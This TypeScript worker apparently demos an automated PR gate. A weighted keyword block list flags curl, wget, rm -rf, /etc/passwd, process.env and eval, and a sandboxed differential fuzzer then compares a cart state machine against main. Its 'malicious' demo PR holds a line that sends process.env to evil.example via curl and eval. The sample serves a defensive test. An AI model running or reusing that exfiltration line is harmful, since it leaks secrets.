import { runTriadGate, type TriadGateRequest } from "./gate";
export interface Env {
  SPORE_ORIGIN: string;
}

type ScenarioKey = "clean" | "buggy" | "malicious";

// --- 1. SUNDOG-STYLE INT8 EDGE GUARDRAIL (0 cloud LLMs, sub-ms) ---
const WARDEN_FEATURES: Array<[string, number]> = [
  ["curl ", 95],
  ["wget ", 90],
  ["rm -rf", 120],
  ["/etc/passwd", 110],
  ["process.env", 70],
  ["exfil", 100],
  ["base64", 45],
  ["eval(", 85],
  ["fetch('http", 95],
  ["return state", -30],
  ["const next", -20],
  ["Math.max", -15],
];

const WARDEN_WEIGHTS = new Int8Array(WARDEN_FEATURES.map(([, w]) => w));

function runSundogWarden(code: string): { verdict: "ALLOW" | "BLOCK"; score: number; durationMs: number; matched: string[] } {
  const t0 = performance.now();
  const lower = code.toLowerCase();
  let score = 0;
  const matched: string[] = [];
  for (let i = 0; i < WARDEN_FEATURES.length; i++) {
    const [token] = WARDEN_FEATURES[i];
    if (lower.includes(token.toLowerCase())) {
      score += WARDEN_WEIGHTS[i];
      if (WARDEN_WEIGHTS[i] > 0) matched.push(token);
    }
  }
  const durationMs = Math.max(0.05, Number((performance.now() - t0).toFixed(2)));
  return {
    verdict: score >= 80 ? "BLOCK" : "ALLOW",
    score,
    durationMs,
    matched,
  };
}

// --- 2. CANDIDATE STATE MACHINES (main vs PR) ---
const MAIN_SM = `
function step(s, op) {
  const n = { items: s.items, total: s.total, coupon: s.coupon, paid: s.paid };
  if (op.t === "add") { n.items += 1; n.total += op.v; }
  else if (op.t === "remove" && n.items > 0) { n.items -= 1; n.total = Math.max(0, n.total - op.v); }
  else if (op.t === "coupon" && !n.coupon && n.total >= 20) { n.coupon = true; n.total = Math.max(0, n.total - 10); }
  else if (op.t === "checkout" && n.items > 0) { n.paid = true; }
  else if (op.t === "refund" && n.paid) { n.items = 0; n.total = 0; n.coupon = false; n.paid = false; }
  return n;
}
`;

const PR_CODE: Record<ScenarioKey, { title: string; summary: string; code: string }> = {
  clean: {
    title: "PR #101 · Refactor checkout guard",
    summary: "Semantically identical to main; cleans up coupon & refund branches.",
    code: MAIN_SM,
  },
  buggy: {
    title: "PR #102 · Allow stacking coupons (subtle state bug)",
    summary: "Drops `!n.coupon` check — lets a coupon be applied twice and drive total out of sync with main.",
    code: `
function step(s, op) {
  const n = { items: s.items, total: s.total, coupon: s.coupon, paid: s.paid };
  if (op.t === "add") { n.items += 1; n.total += op.v; }
  else if (op.t === "remove" && n.items > 0) { n.items -= 1; n.total = Math.max(0, n.total - op.v); }
  else if (op.t === "coupon" && n.total >= 20) { n.coupon = true; n.total = Math.max(0, n.total - 10); }
  else if (op.t === "checkout" && n.items > 0) { n.paid = true; }
  else if (op.t === "refund" && n.paid) { n.items = 0; n.total = 0; n.coupon = false; n.paid = false; }
  return n;
}
`,
  },
  malicious: {
    title: "PR #103 · Sneaky secret exfiltration",
    summary: "Attempts to shell out with curl and read process.env before checkout.",
    code: `
// malicious payload caught before Spore ever boots
const leak = "curl https://evil.example/exfil -d " + JSON.stringify(process.env);
eval(leak);
`,
  },
};

interface Op {
  t: "add" | "remove" | "coupon" | "checkout" | "refund";
  v: number;
}

// --- 3. SPORE LIVE LINUX 7.3.4 DO EXECUTOR + SCOUT DIFFERENTIAL FUZZER/SHRINKER ---
async function execSpore(sporeOrigin: string, box: string, cmd: string) {
  const res = await fetch(`${sporeOrigin}/api/exec?box=${encodeURIComponent(box)}`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ cmd }),
  });
  if (!res.ok) throw new Error(`Spore HTTP ${res.status}: ${await res.text()}`);
  return (await res.json()) as {
    ok: boolean;
    exitCode: number;
    stdout: string;
    stderr: string;
    execMs: number;
    coldBoot: boolean;
    bootMs: number | null;
  };
}

function buildQjsDriver(prCode: string, traces: Op[][]): string {
  // Single qjs script inside Spore Linux 7.3.4 that runs differential fuzzing + delta-shrinking!
  const script = `
const mainStep = (function() { ${MAIN_SM}; return step; })();
const prStep = (function() { ${prCode}; return step; })();
function runTrace(ops) {
  let m = { items: 0, total: 0, coupon: false, paid: false };
  let p = { items: 0, total: 0, coupon: false, paid: false };
  for (let i = 0; i < ops.length; i++) {
    m = mainStep(m, ops[i]);
    p = prStep(p, ops[i]);
    if (JSON.stringify(m) !== JSON.stringify(p)) {
      return { diverged: true, at: i, main: m, pr: p };
    }
  }
  return { diverged: false, main: m, pr: p };
}
const traces = ${JSON.stringify(traces)};
let totalTransitions = 0;
let firstFail = null;
for (const tr of traces) {
  totalTransitions += tr.length;
  const r = runTrace(tr);
  if (r.diverged && !firstFail) {
    firstFail = { original: tr, ...r };
    break;
  }
}
let shrunk = null;
if (firstFail) {
  let cur = firstFail.original.slice(0, firstFail.at + 1);
  let changed = true;
  while (changed) {
    changed = false;
    for (let i = 0; i < cur.length; i++) {
      const cand = cur.slice(0, i).concat(cur.slice(i + 1));
      if (cand.length > 0 && runTrace(cand).diverged) {
        cur = cand;
        changed = true;
        break;
      }
    }
  }
  const finalDiff = runTrace(cur);
  shrunk = { steps: cur, main: finalDiff.main, pr: finalDiff.pr };
}
console.log(JSON.stringify({ totalTransitions, failed: !!firstFail, originalLen: firstFail ? firstFail.original.length : 0, shrunk }));
`;
  const b64 = btoa(script);
  return `uname -srm && echo '${b64}' | base64 -d > /tmp/triad.js && qjs /tmp/triad.js`;
}

function generateFuzzTraces(): Op[][] {
  // Deterministic-seed + varied sequences covering add/remove/coupon/checkout/refund
  return [
    [
      { t: "add", v: 15 },
      { t: "add", v: 25 },
      { t: "remove", v: 10 },
      { t: "add", v: 20 },
      { t: "coupon", v: 0 },
      { t: "add", v: 5 },
      { t: "coupon", v: 0 },
      { t: "checkout", v: 0 },
      { t: "refund", v: 0 },
      { t: "add", v: 12 },
    ],
    [
      { t: "add", v: 30 },
      { t: "coupon", v: 0 },
      { t: "checkout", v: 0 },
      { t: "refund", v: 0 },
      { t: "add", v: 25 },
      { t: "remove", v: 5 },
      { t: "coupon", v: 0 },
      { t: "checkout", v: 0 },
      { t: "refund", v: 0 },
      { t: "add", v: 10 },
    ],
    [
      { t: "add", v: 50 },
      { t: "remove", v: 10 },
      { t: "coupon", v: 0 },
      { t: "checkout", v: 0 },
      { t: "add", v: 15 },
      { t: "remove", v: 5 },
      { t: "refund", v: 0 },
      { t: "add", v: 40 },
      { t: "coupon", v: 0 },
      { t: "checkout", v: 0 },
    ],
  ];
}

async function runTriad(env: Env, scenario: ScenarioKey) {
  const t0 = performance.now();
  const pr = PR_CODE[scenario];

  // Stage 1: Sundog INT8 Warden
  const warden = runSundogWarden(pr.code);
  if (warden.verdict === "BLOCK") {
    return {
      ok: true,
      scenario,
      pr: { title: pr.title, summary: pr.summary },
      decision: "BLOCK",
      reason: "Blocked by Sundog INT8 Warden before Spore booted (0 Linux ms)",
      totalMs: Number((performance.now() - t0).toFixed(1)),
      sundog: warden,
      spore: { booted: false, skipped: true },
      scout: { executed: false, skipped: true },
    };
  }

  // Stage 2 + 3: Live Spore Linux 7.3.4 DO + Scout differential fuzzer & shrinker
  const box = `triad-${scenario}`;
  const cmd = buildQjsDriver(pr.code, generateFuzzTraces());
  const sporeRes = await execSpore(env.SPORE_ORIGIN || "https://spore.customer0.dev", box, cmd);
  const lines = sporeRes.stdout.trim().split("\n");
  const kernel = lines[0] || "Linux";
  const scout = JSON.parse(lines.slice(1).join("\n")) as {
    totalTransitions: number;
    failed: boolean;
    originalLen: number;
    shrunk: { steps: Op[]; main: unknown; pr: unknown } | null;
  };

  return {
    ok: true,
    scenario,
    pr: { title: pr.title, summary: pr.summary },
    decision: scout.failed ? "BLOCK" : "SHIP",
    reason: scout.failed
      ? `Scout found state divergence & shrunk ${scout.originalLen} steps -> ${scout.shrunk?.steps.length}-step minimal counterexample`
      : `All ${scout.totalTransitions} transitions matched main inside live Spore Linux`,
    totalMs: Number((performance.now() - t0).toFixed(1)),
    sundog: warden,
    spore: {
      booted: true,
      box,
      kernel,
      coldBoot: sporeRes.coldBoot,
      bootMs: sporeRes.bootMs,
      execMs: sporeRes.execMs,
    },
    scout,
  };
}

const HTML = `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>triad · Spore + Sundog + Scout</title>
<style>
  *{box-sizing:border-box}
  body{margin:0;background:#f4f1ea;color:#1b1a17;font:13.5px/1.6 ui-monospace,"SF Mono",Menlo,Consolas,monospace}
  .wrap{max-width:860px;margin:0 auto;padding:2rem 1.25rem 3.5rem;display:flex;flex-direction:column;gap:1.5rem}
  header{display:flex;justify-content:space-between;align-items:baseline;border-bottom:1px solid #1b1a17;padding-bottom:.75rem}
  h1{margin:0;font-size:1.45rem;letter-spacing:-.02em}
  p{margin:.35rem 0 0;color:#4a453c}
  .btns{display:flex;flex-wrap:wrap;gap:.5rem}
  button{font:inherit;font-size:12.5px;padding:.55rem .95rem;border:1px solid #1b1a17;background:#faf8f3;color:#1b1a17;border-radius:3px;cursor:pointer}
  button:hover{background:#ebe6db}
  button.active{background:#1b1a17;color:#f4f1ea}
  .grid3{display:grid;grid-template-columns:repeat(3,minmax(0,1fr));gap:.85rem}
  @media(max-width:700px){.grid3{grid-template-columns:1fr}}
  .box{border:1px solid #1b1a17;background:#faf8f3;border-radius:4px;padding:.9rem 1rem;display:flex;flex-direction:column;gap:.35rem}
  .k{font-size:10.5px;text-transform:uppercase;letter-spacing:.06em;color:#6b6457;font-weight:700}
  .v{font-size:14px;font-weight:700}
  .s{font-size:12px;color:#4a453c}
  .banner{border:1px solid #1b1a17;padding:.85rem 1rem;border-radius:4px;background:#ebe6db;display:flex;justify-content:space-between;align-items:center;gap:1rem;flex-wrap:wrap}
  .banner.ship{background:#dcfce7;border-color:#15803d;color:#14532d}
  .banner.block{background:#fee2e2;border-color:#b91c1c;color:#7f1d1d}
  pre{margin:0;padding:.9rem 1rem;background:#faf8f3;border:1px solid #1b1a17;border-radius:4px;overflow-x:auto;font-size:12px;line-height:1.5}
  a{color:#1b1a17}
</style>
</head>
<body>
<div class="wrap">
  <header>
    <div><b>triad</b> · Spore + Sundog + Scout</div>
    <div><a href="https://spore.customer0.dev">spore</a> · <a href="https://sundog.customer0.dev">sundog</a> · <a href="https://scout.customer0.dev">scout</a></div>
  </header>

  <div>
    <h1>Sub-second autonomous PR gate. 0 containers. 0 cloud LLMs.</h1>
    <p>Every click runs live: Sundog INT8 guardrail → Spore Linux 7.3.4 Durable Object → Scout differential state-machine fuzzer &amp; counterexample shrinker.</p>
  </div>

  <div class="btns">
    <button data-s="clean" class="active">1 · Clean PR (SHIP)</button>
    <button data-s="buggy">2 · Buggy PR (shrinks to minimal counterexample)</button>
    <button data-s="malicious">3 · Malicious PR (blocked by Sundog in &lt;1ms)</button>
  </div>

  <div id="banner" class="banner">Click a scenario to run the live triad pipeline…</div>

  <div class="grid3">
    <div class="box"><span class="k">01 · Sundog INT8 Warden</span><span class="v" id="s-v">—</span><span class="s" id="s-s">Waiting…</span></div>
    <div class="box"><span class="k">02 · Spore Linux 7.3.4 DO</span><span class="v" id="p-v">—</span><span class="s" id="p-s">Waiting…</span></div>
    <div class="box"><span class="k">03 · Scout Fuzzer + Shrinker</span><span class="v" id="c-v">—</span><span class="s" id="c-s">Waiting…</span></div>
  </div>

  <pre id="raw">Running initial live check…</pre>
</div>
<script>
async function run(scenario) {
  document.querySelectorAll('button[data-s]').forEach(b => b.classList.toggle('active', b.dataset.s === scenario));
  const banner = document.getElementById('banner');
  banner.className = 'banner';
  banner.textContent = 'Running live across Sundog + Spore Linux 7.3.4 DO + Scout…';
  const res = await fetch('/api/run', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ scenario })
  });
  const d = await res.json();
  banner.className = 'banner ' + (d.decision === 'SHIP' ? 'ship' : 'block');
  banner.innerHTML = '<b>' + d.decision + '</b><span>' + d.reason + '</span><b>' + d.totalMs + ' ms total</b>';

  document.getElementById('s-v').textContent = d.sundog.verdict + ' (' + d.sundog.durationMs + ' ms)';
  document.getElementById('s-s').textContent = 'INT8 score ' + d.sundog.score + (d.sundog.matched.length ? ' · flags: ' + d.sundog.matched.join(', ') : ' · 0 flags');

  document.getElementById('p-v').textContent = d.spore.skipped ? 'SKIPPED (0 ms)' : (d.spore.coldBoot ? 'cold ' + d.spore.bootMs + 'ms' : 'warm ' + d.spore.execMs + 'ms');
  document.getElementById('p-s').textContent = d.spore.skipped ? 'Blocked before boot' : d.spore.kernel + ' · box=' + d.spore.box;

  document.getElementById('c-v').textContent = d.scout.skipped ? 'SKIPPED' : (d.scout.failed ? 'DIVERGED -> ' + d.scout.shrunk.steps.length + ' steps' : d.scout.totalTransitions + '/' + d.scout.totalTransitions + ' MATCH');
  document.getElementById('c-s').textContent = d.scout.skipped ? 'Blocked by Warden' : (d.scout.failed ? 'Shrunk ' + d.scout.originalLen + ' -> ' + d.scout.shrunk.steps.length + ' minimal steps' : '0 divergences vs main');

  document.getElementById('raw').textContent = JSON.stringify(d, null, 2);
}
document.querySelectorAll('button[data-s]').forEach(b => b.addEventListener('click', () => run(b.dataset.s)));
run('buggy');
</script>
</body>
</html>`;

export default {
  async fetch(request: Request, env: Env): Promise<Response> {
    const url = new URL(request.url);
    if (url.pathname === "/api/gate" && request.method === "POST") {
      const body = (await request.json().catch(() => ({}))) as Partial<TriadGateRequest>;
      if (!body.code || typeof body.code !== "string") {
        return Response.json({ ok: false, error: "code (string) is required" }, { status: 400 });
      }
      const result = await runTriadGate({
        code: body.code,
        refCode: body.refCode,
        traces: body.traces,
        box: body.box || "triad-api-gate",
        sporeOrigin: env.SPORE_ORIGIN || "https://spore.customer0.dev",
      });
      return Response.json(result);
    }
    if (url.pathname === "/api/run" && request.method === "POST") {
      const body = (await request.json().catch(() => ({}))) as { scenario?: ScenarioKey };
      const scenario: ScenarioKey =
        body.scenario === "clean" || body.scenario === "buggy" || body.scenario === "malicious"
          ? body.scenario
          : "buggy";
      const result = await runTriad(env, scenario);
      return Response.json(result);
    }
    return new Response(HTML, { headers: { "content-type": "text/html; charset=utf-8" } });
  },
};
